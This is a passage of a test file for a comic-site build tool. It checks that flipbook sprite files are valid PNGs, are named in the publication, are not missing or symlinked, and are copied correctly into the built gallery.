    const dir = await comicWithSprite('not-png', JPEG_HEAD);
    const result = await checkFiles(dir, 3, ['flip/s001.png']);
    expect(result.ok).toBe(false);
    expect(result.problems).toContain('flip/s001.png is not a PNG picture');
  });

  it('refuses a sprite the publication does not name', async () => {
    const dir = await comicWithSprite('extra-sprite');
    await writeFile(join(dir, 'flip', 's002.png'), PNG_HEAD);
    const result = await checkFiles(dir, 3, ['flip/s001.png']);
    expect(result.ok).toBe(false);
    expect(result.problems).toContain('flip/s002.png is not one of this comic\'s flip pictures');
  });

  it('refuses a named sprite that is missing', async () => {
    const dir = await makeComic('missing-sprite', { flipbooks: [FLIP_BOOK], flipSprites: FLIP_SPRITES });
    const result = await checkFiles(dir, 3, ['flip/s001.png']);
    expect(result.ok).toBe(false);
    expect(result.problems).toContain('flip/s001.png is missing');
  });

  it('refuses any other file in the flip folder', async () => {
    const dir = await comicWithSprite('odd-name');
    await writeFile(join(dir, 'flip', 'boom.png'), PNG_HEAD);
    const result = await checkFiles(dir, 3, ['flip/s001.png']);
    expect(result.ok).toBe(false);
    expect(result.problems).toContain('flip/boom.png is not part of a publication');
  });

  it('refuses a sprite that is a symlink', async () => {
    const dir = await comicWithSprite('linked');
    const outside = join(root, 'outside.png');
    await writeFile(outside, PNG_HEAD);
    await rm(join(dir, 'flip', 's001.png'));
    await symlink(outside, join(dir, 'flip', 's001.png'));
    const result = await checkFiles(dir, 3, ['flip/s001.png']);
    expect(result.ok).toBe(false);
    expect(result.problems).toContain('flip/s001.png is a symlink');
  });
});

describe('main: a comic with a flipbook', () => {
  it('copies its sprites and keeps the comic in the gallery', async () => {
    await makeComic('bouncy', { flipbooks: [FLIP_BOOK], flipSprites: FLIP_SPRITES }, {
      extraFiles: { 'flip/s001.png': PNG_HEAD },
    });
    const dist = join(root, 'dist');
    const result = await main(join(root, 'comics'), dist);

    expect(result.built).toEqual(['bouncy']);
    expect(result.skipped).toEqual([]);
    const sprite = await readFile(join(dist, 'comics', 'bouncy', 'flip', 's001.png'));
    expect(sprite.equals(PNG_HEAD)).toBe(true);
    // The checked publication.json is copied as it was written.
    const copied = JSON.parse(await readFile(join(dist, 'comics', 'bouncy', 'publication.json'), 'utf8'));
    expect(copied.flipSprites).toEqual(FLIP_SPRITES);
    // And the reader page is still written from the checked values.
    const html = await readFile(join(dist, 'comics', 'bouncy', 'index.html'), 'utf8');
    expect(html).toContain('<title>The Moon Rocket</title>');
  });

  it('skips a comic whose sprite is not a PNG, and builds the rest', async () => {
    await makeComic('broken', { flipbooks: [FLIP_BOOK], flipSprites: FLIP_SPRITES }, {
      extraFiles: { 'flip/s001.png': JPEG_HEAD },
    });
    await makeComic('fine');
    const result = await main(join(root, 'comics'), join(root, 'dist'));
    expect(result.built).toEqual(['fine']);
    expect(result.skipped).toEqual(['broken']);
  });

  it('builds a comic without flip data exactly as before', async () => {
    await makeComic('still');
    await main(join(root, 'comics'), join(root, 'dist'));
    const html = await readFile(join(root, 'dist', 'comics', 'still', 'index.html'), 'utf8');
    expect(html).toBe(readerHtml({ title: 'The Moon Rocket', credit: 'Nova', pageFiles: pageFileNames(3) }));
    expect(existsSync(join(root, 'dist', 'comics', 'still', 'flip'))).toBe(false);
  });
});
